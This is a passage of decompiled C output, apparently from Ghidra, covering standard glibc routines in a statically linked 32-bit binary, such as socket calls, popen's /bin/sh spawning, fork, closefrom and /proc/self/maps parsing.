        *param_3 = iVar3 << 0x1a | 0x40000;
      }
      __close_nocancel(iVar2);
    }
  }
LAB_08065bd5:
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    __stack_chk_fail();
  }
  return;
LAB_08065b40:
  pcVar5 = pcVar7;
  if (pcVar7 == local_420 + iVar3) goto LAB_08065b10;
  goto LAB_08065b44;
}

// ---- connect @ 08065e60 ----

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  int in_GS_OFFSET;
  int local_1c;
  sockaddr *local_18;
  socklen_t local_14;
  int local_10;
  
  local_10 = *(int *)(in_GS_OFFSET + 0x14);
  local_1c = __fd;
  local_18 = __addr;
  local_14 = __len;
  iVar1 = __syscall_cancel(3,&local_1c,0,0,0,0,0x66);
  if (local_10 == *(int *)(in_GS_OFFSET + 0x14)) {
    return iVar1;
  }
  __stack_chk_fail();
}

// ---- recvfrom @ 080661f0 ----

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  ssize_t sVar1;
  int in_GS_OFFSET;
  int local_28;
  void *local_24;
  size_t local_20;
  int local_1c;
  sockaddr *local_18;
  socklen_t *local_14;
  int local_10;
  
  local_10 = *(int *)(in_GS_OFFSET + 0x14);
  local_28 = __fd;
  local_24 = __buf;
  local_20 = __n;
  local_1c = __flags;
  local_18 = __addr;
  local_14 = __addr_len;
  sVar1 = __syscall_cancel(0xc,&local_28,0,0,0,0,0x66);
  if (local_10 == *(int *)(in_GS_OFFSET + 0x14)) {
    return sVar1;
  }
  __stack_chk_fail();
}

// ---- sendto @ 080662c0 ----

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  int in_GS_OFFSET;
  int local_28;
  void *local_24;
  size_t local_20;
  int local_1c;
  sockaddr *local_18;
  socklen_t local_14;
  int local_10;
  
  local_10 = *(int *)(in_GS_OFFSET + 0x14);
  local_28 = __fd;
  local_24 = __buf;
  local_20 = __n;
  local_1c = __flags;
  local_18 = __addr;
  local_14 = __addr_len;
  sVar1 = __syscall_cancel(0xb,&local_28,0,0,0,0,0x66);
  if (local_10 == *(int *)(in_GS_OFFSET + 0x14)) {
    return sVar1;
  }
  __stack_chk_fail();
}

// ---- socket @ 08066520 ----
int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  uint uVar2;
  int in_GS_OFFSET;
  
  iVar1 = *(int *)(in_GS_OFFSET + 0x14);
  uVar2 = (**(code **)(in_GS_OFFSET + 0x10))(__domain,__type,__protocol);
  if (0xfffff000 < uVar2) {
    *(uint *)(in_GS_OFFSET + -8) = -uVar2;
    uVar2 = 0xffffffff;
  }
  if (iVar1 == *(int *)(in_GS_OFFSET + 0x14)) {
    return uVar2;
  }
  __stack_chk_fail();
}

// ---- check_one_fd @ 08069c90 ----
void __regparm3 check_one_fd(int param_1,int param_2)

{
  int iVar1;
  char *pcVar2;
  int iVar3;
  int in_GS_OFFSET;
  undefined1 local_88 [16];
  uint local_78;
  int local_68;
  int local_64;
  undefined4 uStack_14;
  
  uStack_14 = 0x8069c9d;
  iVar1 = __fcntl64_nocancel(param_1,1);
  if ((iVar1 == -1) && (*(int *)(in_GS_OFFSET + -8) == 9)) {
    iVar1 = 0x103;
    pcVar2 = "/dev/null";
    if (param_2 != 0x20000) {
      iVar1 = 0x107;
      pcVar2 = "/dev/full";
    }
    iVar3 = __open_nocancel(pcVar2,param_2,0);
    if ((((param_1 != iVar3) || (iVar3 = __fstat64_time64(param_1,local_88), iVar3 != 0)) ||
        ((local_78 & 0xf000) != 0x2000)) || (iVar1 != local_68 || local_64 != 0)) {
      do {
      } while( true );
    }
  }
  return;
}

// ---- __getrandom_fork_subprocess @ 08069fb0 ----

void __getrandom_fork_subprocess(void)

{
  return;
}

// ---- __isoc23_strtoul @ 0806a780 ----
void __isoc23_strtoul(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  int in_GS_OFFSET;
  
  ____strtoul_l_internal(param_1,param_2,param_3,0,1,*(undefined4 *)(in_GS_OFFSET + -0x28));
  return;
}

// ---- __isoc23_strtoul_l @ 0806ad70 ----

void __isoc23_strtoul_l(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  ____strtoul_l_internal(param_1,param_2,param_3,0,1,param_4);
  return;
}

// ---- _IO_proc_open @ 080701d0 ----
uint * _IO_proc_open(uint *param_1,int param_2,char *param_3)

{
  char cVar1;
  bool bVar2;
  int iVar3;
  uint uVar4;
  uint *puVar5;
  uint __fd;
  int in_GS_OFFSET;
  bool bVar6;
  int iVar7;
  uint local_b4;
  uint local_b0;
  code *local_98;
  undefined4 local_94;
  uint local_88 [2];
  char *local_80;
  undefined *local_7c;
  undefined *local_78;
  int local_74;
  undefined4 local_70;
  posix_spawn_file_actions_t local_6c;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x80701d9;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  cVar1 = *param_3;
  if (cVar1 == '\0') {
LAB_0807022f:
    *(undefined4 *)(in_GS_OFFSET + -8) = 0x16;
  }
  else {
    bVar2 = false;
    uVar4 = 0;
    __fd = 0;
    do {
      param_3 = param_3 + 1;
      if (cVar1 == 'r') {
        __fd = 1;
      }
      else if (cVar1 == 'w') {
        uVar4 = 1;
      }
      else {
        if (cVar1 != 'e') goto LAB_0807022f;
        bVar2 = true;
      }
      cVar1 = *param_3;
    } while (cVar1 != '\0');
    if (__fd == uVar4) goto LAB_0807022f;
    if (param_1[0xe] == 0xffffffff) {
      iVar3 = pipe2((int *)local_88,0x80000);
      if (-1 < iVar3) {
        if (__fd != 0) {
          local_b4 = 8;
        }
        else {
          local_b4 = 4;
        }
        local_b0 = (uint)(__fd == 0);
        posix_spawn_file_actions_init(&local_6c);
        uVar4 = local_88[__fd];
        if (uVar4 == __fd) {
          uVar4 = fcntl(__fd,0x406,0);
          if (-1 < (int)uVar4) {
            __close_nocancel(local_88[__fd]);
            local_88[__fd] = uVar4;
            goto LAB_080702cb;
          }
        }
        else {
LAB_080702cb:
          iVar3 = posix_spawn_file_actions_adddup2(&local_6c,uVar4,__fd);
          if (iVar3 == 0) {
            local_98 = unlock;
            local_94 = 0;
            __libc_cleanup_push_defer(&local_98);
            iVar3 = *(int *)(in_GS_OFFSET + 8);
            iVar7 = param_2;
            puVar5 = proc_file_chain;
            if ((*(int *)(in_GS_OFFSET + 0xc) == 0) && (DAT_080f8f98 == 0)) {
              proc_file_chain_lock = 1;
            }
            else if (iVar3 == DAT_080f8f98) {
              DAT_080f8f94 = DAT_080f8f94 + 1;
              iVar3 = DAT_080f8f98;
            }
            else {
              LOCK();
              bVar6 = proc_file_chain_lock == 0;
              if (bVar6) {
                proc_file_chain_lock = 1;
              }
              UNLOCK();
              if (!bVar6) {
                __lll_lock_wait_private(&proc_file_chain_lock);
                iVar7 = param_2;
                puVar5 = proc_file_chain;
              }
            }
            for (; DAT_080f8f98 = iVar3, puVar5 != (uint *)0x0; puVar5 = (uint *)puVar5[0x27]) {
              if ((__fd != puVar5[0xe]) &&
                 (param_2 = posix_spawn_file_actions_addclose(&local_6c,puVar5[0xe]), param_2 != 0))
              goto LAB_0807043d;
              iVar3 = DAT_080f8f98;
            }
            local_80 = "sh";
            local_70 = 0;
            local_7c = &DAT_080bc9f1;
            local_78 = &DAT_080bc9f4;
            local_74 = iVar7;
            param_2 = posix_spawn((pid_t *)(param_1 + 0x26),"/bin/sh",&local_6c,
                                  (posix_spawnattr_t *)0x0,&local_80,environ);
            if (param_2 == 0) {
              __close_nocancel(local_88[__fd]);
              puVar5 = local_88 + local_b0;
              if (!bVar2) {
                fcntl(*puVar5,2,0);
              }
              param_1[0xe] = *puVar5;
              puVar5 = proc_file_chain;
              proc_file_chain = param_1;
              param_1[0x27] = (uint)puVar5;
            }
LAB_0807043d:
            iVar3 = proc_file_chain_lock;
            if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
              if (DAT_080f8f94 == 0) {
                DAT_080f8f98 = 0;
                proc_file_chain_lock = 0;
              }
              else {
LAB_08070520:
                DAT_080f8f94 = DAT_080f8f94 + -1;
              }
            }
            else {
              if (DAT_080f8f94 != 0) goto LAB_08070520;
              DAT_080f8f98 = 0;
              LOCK();
              proc_file_chain_lock = 0;
              UNLOCK();
              if (1 < iVar3) {
                __lll_lock_wake_private(&proc_file_chain_lock);
              }
            }
            __libc_cleanup_pop_restore(&local_98);
            posix_spawn_file_actions_destroy(&local_6c);
            if (param_2 == 0) {
              *param_1 = *param_1 & 0xfffffff3 | local_b4;
              goto LAB_0807023e;
            }
            *(int *)(in_GS_OFFSET + -8) = param_2;
          }
        }
        __close_nocancel(local_88[__fd]);
        __close_nocancel(local_88[local_b0]);
      }
    }
  }
  param_1 = (uint *)0x0;
LAB_0807023e:
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    __stack_chk_fail(param_2);
  }
  return param_1;
}

// ---- _Fork @ 0807bcf0 ----
uint _Fork(void)

{
  uint uVar1;
  int in_GS_OFFSET;
  undefined1 local_28 [8];
  int local_20;
  
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  __abort_lock_rdlock(local_28);
  uVar1 = (**(code **)(in_GS_OFFSET + 0x10))();
  if (uVar1 < 0xfffff001) {
    if (uVar1 == 0) {
      *(int *)(*(int *)(in_GS_OFFSET + 8) + 0x6c) = *(int *)(in_GS_OFFSET + 8) + 0x6c;
      (**(code **)(in_GS_OFFSET + 0x10))();
      __getrandom_fork_subprocess();
    }
  }
  else {
    *(uint *)(in_GS_OFFSET + -8) = -uVar1;
    uVar1 = 0xffffffff;
  }
  __abort_lock_unlock(local_28);
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    __stack_chk_fail();
  }
  return uVar1;
}

// ---- __clone3 @ 0807de80 ----
int __clone3(int param_1,undefined4 param_2,int param_3,undefined4 param_4)

{
  undefined1 *puVar1;
  byte bVar2;
  code *pcVar3;
  bool bVar4;
  undefined4 uVar5;
  int iVar6;
  undefined4 uVar7;
  int iVar8;
  uint uVar9;
  __off_t _Var10;
  undefined1 *puVar11;
  char *pcVar12;
  undefined1 *puVar13;
  int in_GS_OFFSET;
  undefined8 uVar14;
  undefined1 auStack_440 [16];
  ushort uStack_430;
  byte bStack_42d;
  int iStack_40;
  undefined4 uStack_34;
  undefined4 uStack_30;
  undefined4 uStack_2c;
  int iStack_1c;
  char cStack_18;
  
  uVar5 = param_4;
  iVar6 = -0x16;
  if ((param_1 == 0) || (param_3 == 0)) {
code_r0x08069de0:
    *(undefined4 *)((int)register0x00000010 + -4) = 0x8069de5;
    *(int *)(in_GS_OFFSET + -8) = -iVar6;
    return -1;
  }
  pcVar3 = (code *)swi(0x80);
  uVar14 = (*pcVar3)();
  iVar6 = (int)uVar14;
  if (iVar6 != 0) {
    register0x00000010 = (BADSPACEBASE *)&param_1;
    if (-1 < iVar6) {
      return iVar6;
    }
    goto code_r0x08069de0;
  }
  uVar7 = (*(code *)((ulonglong)uVar14 >> 0x20))();
  (**(code **)(in_GS_OFFSET + 0x10))();
  uStack_2c = uVar5;
  uStack_34 = 0x807dee9;
  iStack_40 = *(int *)(in_GS_OFFSET + 0x14);
  uStack_30 = uVar7;
  iVar6 = __open_nocancel("/proc/self/fd/",0x10000,0);
  if (iVar6 == -1) {
    if ((*(int *)(in_GS_OFFSET + -8) - 0x17U < 2 || *(int *)(in_GS_OFFSET + -8) == 0xc) &&
       (cStack_18 != '\0')) {
      iVar6 = iStack_1c;
      if (iStack_1c != 0x7fffffff) {
        while (iVar8 = __close_nocancel(iVar6), iVar8 != 0) {
          if (((iVar8 == -1) && (*(int *)(in_GS_OFFSET + -8) != 9)) ||
             (iVar6 = iVar6 + 1, iVar6 == 0x7fffffff)) break;
        }
      }
      iVar6 = __open_nocancel("/proc/self/fd/",0x10000,0);
      if (iVar6 != -1) goto LAB_0807df2f;
    }
    iVar8 = 0;
  }
  else {
LAB_0807df2f:
LAB_0807df40:
    do {
      iVar8 = getdents64(iVar6,auStack_440,0x400);
      if (iVar8 == -1) break;
      if (iVar8 == 0) {
        iVar8 = 1;
        goto LAB_0807e036;
      }
      puVar1 = auStack_440 + iVar8;
      bVar4 = false;
      puVar13 = auStack_440 + uStack_430;
      puVar11 = auStack_440;
      bVar2 = bStack_42d;
      if (bStack_42d == 0x2e) goto LAB_0807dff2;
      while( true ) {
        uVar9 = (uint)bVar2;
        if ((int)(char)bVar2 - 0x30U < 10) {
          pcVar12 = puVar11 + 0x13;
          iVar8 = 0;
          do {
            pcVar12 = pcVar12 + 1;
            iVar8 = (int)(char)((char)uVar9 + -0x30) + iVar8 * 10;
            uVar9 = (uint)*pcVar12;
          } while (uVar9 - 0x30 < 10);
        }
        else {
          iVar8 = 0;
        }
        if (iVar6 == iVar8) goto LAB_0807dff2;
        if (iVar8 < iStack_1c) goto LAB_0807dff2;
        __close_nocancel(iVar8);
        if (puVar1 == puVar13) break;
        bVar4 = true;
        puVar11 = puVar13;
        while( true ) {
          puVar13 = puVar11 + *(ushort *)(puVar11 + 0x10);
          bVar2 = puVar11[0x13];
          if (puVar11[0x13] != 0x2e) break;
LAB_0807dff2:
          puVar11 = puVar13;
          if (puVar1 == puVar13) {
            if (bVar4) goto LAB_0807e018;
            goto LAB_0807df40;
          }
        }
      }
LAB_0807e018:
      _Var10 = lseek(iVar6,0,0);
    } while (-1 < _Var10);
    iVar8 = 0;
LAB_0807e036:
    __close_nocancel(iVar6);
  }
  if (iStack_40 != *(int *)(in_GS_OFFSET + 0x14)) {
    __stack_chk_fail();
  }
  return iVar8;
}

// ---- FUN_0807debd @ 0807debd ----
undefined4 __regparm3 FUN_0807debd(undefined4 param_1,code *param_2)

{
  undefined1 *puVar1;
  byte bVar2;
  bool bVar3;
  undefined4 uVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  __off_t _Var8;
  undefined1 *puVar9;
  char *pcVar10;
  undefined1 *puVar11;
  int in_GS_OFFSET;
  undefined1 auStack_430 [16];
  ushort uStack_420;
  byte bStack_41d;
  int iStack_30;
  undefined4 uStack_24;
  undefined4 uStack_20;
  int iStack_c;
  char cStack_8;
  
  uVar4 = (*param_2)();
  (**(code **)(in_GS_OFFSET + 0x10))();
  uStack_24 = 0x807dee9;
  iStack_30 = *(int *)(in_GS_OFFSET + 0x14);
  uStack_20 = uVar4;
  iVar5 = __open_nocancel("/proc/self/fd/",0x10000,0);
  if (iVar5 == -1) {
    if ((*(int *)(in_GS_OFFSET + -8) - 0x17U < 2 || *(int *)(in_GS_OFFSET + -8) == 0xc) &&
       (cStack_8 != '\0')) {
      iVar5 = iStack_c;
      if (iStack_c != 0x7fffffff) {
        while (iVar6 = __close_nocancel(iVar5), iVar6 != 0) {
          if (((iVar6 == -1) && (*(int *)(in_GS_OFFSET + -8) != 9)) ||
             (iVar5 = iVar5 + 1, iVar5 == 0x7fffffff)) break;
        }
      }
      iVar5 = __open_nocancel("/proc/self/fd/",0x10000,0);
      if (iVar5 != -1) goto LAB_0807df2f;
    }
    uVar4 = 0;
  }
  else {
LAB_0807df2f:
LAB_0807df40:
    do {
      iVar6 = getdents64(iVar5,auStack_430,0x400);
      if (iVar6 == -1) break;
      if (iVar6 == 0) {
        uVar4 = 1;
        goto LAB_0807e036;
      }
      puVar1 = auStack_430 + iVar6;
      bVar3 = false;
      puVar11 = auStack_430 + uStack_420;
      puVar9 = auStack_430;
      bVar2 = bStack_41d;
      if (bStack_41d == 0x2e) goto LAB_0807dff2;
      while( true ) {
        uVar7 = (uint)bVar2;
        if ((int)(char)bVar2 - 0x30U < 10) {
          pcVar10 = puVar9 + 0x13;
          iVar6 = 0;
          do {
            pcVar10 = pcVar10 + 1;
            iVar6 = (int)(char)((char)uVar7 + -0x30) + iVar6 * 10;
            uVar7 = (uint)*pcVar10;
          } while (uVar7 - 0x30 < 10);
        }
        else {
          iVar6 = 0;
        }
        if (iVar5 == iVar6) goto LAB_0807dff2;
        if (iVar6 < iStack_c) goto LAB_0807dff2;
        __close_nocancel(iVar6);
        if (puVar1 == puVar11) break;
        bVar3 = true;
        puVar9 = puVar11;
        while( true ) {
          puVar11 = puVar9 + *(ushort *)(puVar9 + 0x10);
          bVar2 = puVar9[0x13];
          if (puVar9[0x13] != 0x2e) break;
LAB_0807dff2:
          puVar9 = puVar11;
          if (puVar1 == puVar11) {
            if (bVar3) goto LAB_0807e018;
            goto LAB_0807df40;
          }
        }
      }
LAB_0807e018:
      _Var8 = lseek(iVar5,0,0);
    } while (-1 < _Var8);
    uVar4 = 0;
LAB_0807e036:
    __close_nocancel(iVar5);
  }
  if (iStack_30 != *(int *)(in_GS_OFFSET + 0x14)) {
    __stack_chk_fail();
  }
  return uVar4;
}

// ---- __closefrom_fallback @ 0807dee0 ----
undefined4 __closefrom_fallback(int param_1,char param_2)

{
  undefined1 *puVar1;
  byte bVar2;
  bool bVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  __off_t _Var7;
  undefined1 *puVar8;
  char *pcVar9;
  undefined1 *puVar10;
  undefined4 uVar11;
  int in_GS_OFFSET;
  undefined1 local_420 [16];
  ushort local_410;
  byte local_40d;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x807dee9;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar4 = __open_nocancel("/proc/self/fd/",0x10000,0);
  if (iVar4 == -1) {
    if ((*(int *)(in_GS_OFFSET + -8) - 0x17U < 2 || *(int *)(in_GS_OFFSET + -8) == 0xc) &&
       (param_2 != '\0')) {
      iVar4 = param_1;
      if (param_1 != 0x7fffffff) {
        while (iVar5 = __close_nocancel(iVar4), iVar5 != 0) {
          if (((iVar5 == -1) && (*(int *)(in_GS_OFFSET + -8) != 9)) ||
             (iVar4 = iVar4 + 1, iVar4 == 0x7fffffff)) break;
        }
      }
      iVar4 = __open_nocancel("/proc/self/fd/",0x10000,0);
      if (iVar4 != -1) goto LAB_0807df2f;
    }
    uVar11 = 0;
  }
  else {
LAB_0807df2f:
LAB_0807df40:
    do {
      iVar5 = getdents64(iVar4,local_420,0x400);
      if (iVar5 == -1) break;
      if (iVar5 == 0) {
        uVar11 = 1;
        goto LAB_0807e036;
      }
      puVar1 = local_420 + iVar5;
      bVar3 = false;
      puVar10 = local_420 + local_410;
      puVar8 = local_420;
      bVar2 = local_40d;
      if (local_40d == 0x2e) goto LAB_0807dff2;
      while( true ) {
        uVar6 = (uint)bVar2;
        if ((int)(char)bVar2 - 0x30U < 10) {
          pcVar9 = puVar8 + 0x13;
          iVar5 = 0;
          do {
            pcVar9 = pcVar9 + 1;
            iVar5 = (int)(char)((char)uVar6 + -0x30) + iVar5 * 10;
            uVar6 = (uint)*pcVar9;
          } while (uVar6 - 0x30 < 10);
        }
        else {
          iVar5 = 0;
        }
        if (iVar4 == iVar5) goto LAB_0807dff2;
        if (iVar5 < param_1) goto LAB_0807dff2;
        __close_nocancel(iVar5);
        if (puVar1 == puVar10) break;
        bVar3 = true;
        puVar8 = puVar10;
        while( true ) {
          puVar10 = puVar8 + *(ushort *)(puVar8 + 0x10);
          bVar2 = puVar8[0x13];
          if (puVar8[0x13] != 0x2e) break;
LAB_0807dff2:
          puVar8 = puVar10;
          if (puVar1 == puVar10) {
            if (bVar3) goto LAB_0807e018;
            goto LAB_0807df40;
          }
        }
      }
LAB_0807e018:
      _Var7 = lseek(iVar4,0,0);
    } while (-1 < _Var7);
    uVar11 = 0;
LAB_0807e036:
    __close_nocancel(iVar4);
  }
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    __stack_chk_fail();
  }
  return uVar11;
}

// ---- __readonly_area @ 0807e150 ----
undefined4 __readonly_area(uint param_1,int param_2)

{
  char *pcVar1;
  char *pcVar2;
  char cVar3;
  FILE *__stream;
  uint uVar4;
  __ssize_t _Var5;
  uint uVar6;
  uint uVar7;
  undefined4 uVar8;
  int in_GS_OFFSET;
  char *local_30;
  size_t local_2c;
  char *local_28;
  char *local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x807e159;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  __stream = fopen("/proc/self/maps","rce");
  if (__stream == (FILE *)0x0) {
    if ((*(uint *)(in_GS_OFFSET + -8) < 0x19) &&
       ((0x1002004U >> (*(uint *)(in_GS_OFFSET + -8) & 0x1f) & 1) != 0)) goto LAB_0807e348;
  }
  else {
    uVar4 = __stream->_flags;
    __stream->_flags = uVar4 | 0x8000;
    local_30 = (char *)0x0;
    local_2c = 0;
    pcVar2 = local_24;
    if ((uVar4 & 0x10) == 0) {
      uVar4 = param_2 + param_1;
      while( true ) {
        _Var5 = getdelim(&local_30,&local_2c,10,__stream);
        pcVar2 = local_24;
        if (_Var5 < 1) break;
        uVar6 = __isoc23_strtoul(local_30,&local_28,0x10);
        pcVar2 = local_24;
        if (local_28 == local_30) break;
        pcVar1 = local_28 + 1;
        cVar3 = *local_28;
        local_28 = pcVar1;
        if (cVar3 != '-') break;
        uVar7 = __isoc23_strtoul(pcVar1,&local_24,0x10);
        pcVar2 = local_24;
        if ((local_24 == local_28) || (pcVar2 = local_24 + 1, *local_24 != ' ')) break;
        if ((uVar6 < uVar4) && (param_1 < uVar7)) {
          pcVar2 = local_24 + 2;
          if ((local_24[1] == 'r') && (pcVar2 = local_24 + 3, local_24[2] == '-')) {
            if (param_1 < uVar6) {
LAB_0807e2c2:
              if (uVar7 < uVar4) {
                param_2 = (uVar6 + param_2) - uVar7;
              }
              else {
                param_2 = (param_2 - uVar4) + uVar6;
              }
LAB_0807e1fe:
              if (param_2 != 0) goto LAB_0807e20a;
            }
            else if (uVar7 < uVar4) {
              if (param_1 < uVar6) goto LAB_0807e2c2;
              param_2 = (param_2 + param_1) - uVar7;
              goto LAB_0807e1fe;
            }
            local_24 = pcVar2;
            fclose(__stream);
            free(local_30);
            goto LAB_0807e348;
          }
          break;
        }
LAB_0807e20a:
        local_24 = pcVar2;
        pcVar2 = local_24;
        if ((__stream->_flags & 0x10) != 0) break;
      }
    }
    local_24 = pcVar2;
    fclose(__stream);
    free(local_30);
    if (param_2 == 0) {
LAB_0807e348:
      uVar8 = 1;
      goto LAB_0807e303;
    }
  }
  uVar8 = 0xffffffff;
LAB_0807e303:
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return uVar8;
  }
  __stack_chk_fail();
}

// ---- expand_dynamic_string_token @ 0807fa40 ----
void __regparm3 expand_dynamic_string_token(int param_1,char *param_2)

{
  int iVar1;
  size_t sVar2;
  size_t sVar3;
  uint uVar4;
  void *pvVar5;
  char *__s;
  
  iVar1 = _dl_dst_count(param_2);
  if (iVar1 == 0) {
    strdup(param_2);
    return;
  }
  sVar2 = strlen(param_2);
  __s = *(char **)(param_1 + 0x1c8);
  if (__s == (char *)0x0) {
    if (**(char **)(param_1 + 4) != '\0') {
      __libc_assert_fail("(l)->l_name[0] == \'\\0\' || is_rtld_link_map (l)","dl-load.c",0x188,
                         "expand_dynamic_string_token");
    }
    __s = (char *)_dl_get_origin();
    *(char **)(param_1 + 0x1c8) = __s;
    if (__s + -1 < (char *)0xfffffffe) goto LAB_0807faa1;
  }
  else if (__s != (char *)0xffffffff) {
LAB_0807faa1:
    sVar3 = strlen(__s);
    goto LAB_0807faaf;
  }
  sVar3 = 0;
LAB_0807faaf:
  uVar4 = _dl_platformlen;
  if (_dl_platformlen < 0x12) {
    uVar4 = 0x12;
  }
  if (uVar4 < sVar3) {
    uVar4 = sVar3;
  }
  pvVar5 = malloc(sVar2 + 1 + (uVar4 - 4) * iVar1);
  if (pvVar5 != (void *)0x0) {
    _dl_dst_substitute(param_1,param_2,pvVar5);
  }
  return;
}

// ---- register_printf_modifier @ 0809bbc0 ----
undefined4 register_printf_modifier(uint *param_1)

{
  uint uVar1;
  undefined4 uVar2;
  undefined4 *puVar3;
  byte bVar4;
  uint *puVar5;
  int iVar6;
  int in_GS_OFFSET;
  bool bVar7;
  
  uVar1 = *param_1;
  puVar5 = param_1;
  if (uVar1 == 0) {
LAB_0809bbf1:
    uVar2 = 0x16;
LAB_0809bbf6:
    *(undefined4 *)(in_GS_OFFSET + -8) = uVar2;
    return 0xffffffff;
  }
  do {
    if (0xff < uVar1) goto LAB_0809bbf1;
    uVar1 = puVar5[1];
    puVar5 = puVar5 + 1;
  } while (uVar1 != 0);
  if (next_bit - 0x10U < 8) {
    uVar2 = 0x1c;
    goto LAB_0809bbf6;
  }
  LOCK();
  bVar7 = lock == 0;
  if (bVar7) {
    lock = 1;
  }
  UNLOCK();
  if (!bVar7) {
    __lll_lock_wait_private(&lock);
  }
  if ((__printf_modifier_table != (void *)0x0) ||
     (__printf_modifier_table = calloc(0xff,4), __printf_modifier_table != (void *)0x0)) {
    iVar6 = (int)puVar5 - (int)param_1;
    puVar3 = (undefined4 *)malloc(iVar6 + 8);
    if (puVar3 != (undefined4 *)0x0) {
      *puVar3 = *(undefined4 *)((int)__printf_modifier_table + (uint)(byte)*param_1 * 4);
      bVar4 = (byte)next_bit;
      next_bit = next_bit + 1;
      puVar3[1] = 1 << (bVar4 & 0x1f);
      wmemcpy(puVar3 + 2,(wchar_t *)(param_1 + 1),iVar6 >> 2);
      *(undefined4 **)((int)__printf_modifier_table + (uint)(byte)*param_1 * 4) = puVar3;
      uVar2 = puVar3[1];
      goto LAB_0809bcac;
    }
  }
  uVar2 = 0xffffffff;
LAB_0809bcac:
  iVar6 = lock;
  LOCK();
  lock = 0;
  UNLOCK();
  if (1 < iVar6) {
    __lll_lock_wake_private(&lock);
  }
  return uVar2;
}

// ---- __handle_registered_modifier_mb @ 0809bd30 ----
bool __handle_registered_modifier_mb(undefined4 *param_1,int param_2)

{
  byte *pbVar1;
  byte bVar2;
  byte bVar3;
  byte *pbVar4;
  uint *puVar5;
  byte *pbVar6;
  byte *pbVar7;
  uint *puVar8;
  int *piVar9;
  int local_20;
  int local_18;
  byte *local_14;
  
  pbVar4 = (byte *)*param_1;
  piVar9 = *(int **)(__printf_modifier_table + (uint)*pbVar4 * 4);
  if (piVar9 == (int *)0x0) {
    return true;
  }
  bVar2 = pbVar4[1];
  pbVar1 = pbVar4 + 1;
  local_14 = (byte *)0x0;
  local_20 = 0;
  local_18 = 0;
  while (pbVar7 = pbVar1, puVar5 = (uint *)(piVar9 + 2), bVar3 = bVar2, bVar2 == 0) {
    while (piVar9[2] != 0) {
      piVar9 = (int *)*piVar9;
      if (piVar9 == (int *)0x0) goto LAB_0809be30;
    }
LAB_0809be07:
    if (local_20 < (int)pbVar7 - (int)pbVar4) {
      local_18 = piVar9[1];
      local_20 = (int)pbVar7 - (int)pbVar4;
      local_14 = pbVar7;
    }
    piVar9 = (int *)*piVar9;
    if (piVar9 == (int *)0x0) {
LAB_0809be30:
      if (local_18 != 0) {
        *(ushort *)(param_2 + 0xe) = *(ushort *)(param_2 + 0xe) | (ushort)local_18;
        *param_1 = local_14;
      }
      return local_18 == 0;
    }
  }
LAB_0809bdb4:
  while( true ) {
    puVar8 = puVar5;
    pbVar6 = pbVar7;
    if (*puVar8 != 0) break;
    if ((int)pbVar6 - (int)pbVar4 <= local_20) goto LAB_0809bdf0;
    local_18 = piVar9[1];
    piVar9 = (int *)*piVar9;
    local_14 = pbVar6;
    if (piVar9 == (int *)0x0) goto LAB_0809be30;
    pbVar7 = pbVar1;
    puVar5 = (uint *)(piVar9 + 2);
    bVar3 = bVar2;
    local_20 = (int)pbVar6 - (int)pbVar4;
  }
  if ((uint)bVar3 == *puVar8) {
    bVar3 = pbVar6[1];
    pbVar7 = pbVar6 + 1;
    puVar5 = puVar8 + 1;
    if (bVar3 != 0) goto LAB_0809bdb4;
    if (puVar8[1] == 0) goto LAB_0809be07;
  }
LAB_0809bdf0:
  piVar9 = (int *)*piVar9;
  if (piVar9 == (int *)0x0) goto LAB_0809be30;
  pbVar7 = pbVar1;
  puVar5 = (uint *)(piVar9 + 2);
  bVar3 = bVar2;
  goto LAB_0809bdb4;
}

// ---- __handle_registered_modifier_wc @ 0809be90 ----
bool __handle_registered_modifier_wc(int *param_1,int param_2)

{
  int *piVar1;
  int *piVar2;
  int *piVar3;
  int *piVar4;
  int iVar5;
  int *piVar6;
  int local_20;
  int local_18;
  int *local_14;
  
  piVar1 = (int *)*param_1;
  piVar6 = *(int **)(__printf_modifier_table + *piVar1 * 4);
  if (piVar6 == (int *)0x0) {
    return true;
  }
  local_14 = (int *)0x0;
  local_20 = 0;
  local_18 = 0;
  while (piVar1[1] == 0) {
    while (piVar3 = piVar1 + 1, piVar6[2] != 0) {
      piVar6 = (int *)*piVar6;
      if (piVar6 == (int *)0x0) goto LAB_0809bf2d;
    }
LAB_0809bf77:
    iVar5 = (int)piVar3 - (int)piVar1 >> 2;
    if (local_20 < iVar5) {
LAB_0809bf19:
      local_18 = piVar6[1];
      local_20 = iVar5;
      local_14 = piVar3;
    }
    piVar6 = (int *)*piVar6;
    if (piVar6 == (int *)0x0) goto LAB_0809bf2d;
  }
  do {
    piVar3 = piVar1 + 1;
    piVar2 = piVar6 + 2;
    iVar5 = piVar1[1];
    do {
      piVar4 = piVar2;
      if (*piVar4 == 0) {
        iVar5 = (int)piVar3 - (int)piVar1 >> 2;
        if (iVar5 <= local_20) goto LAB_0809bf60;
        goto LAB_0809bf19;
      }
      if (*piVar4 != iVar5) goto LAB_0809bf60;
      iVar5 = piVar3[1];
      piVar3 = piVar3 + 1;
      piVar2 = piVar4 + 1;
    } while (iVar5 != 0);
    if (piVar4[1] == 0) goto LAB_0809bf77;
LAB_0809bf60:
    piVar6 = (int *)*piVar6;
  } while (piVar6 != (int *)0x0);
LAB_0809bf2d:
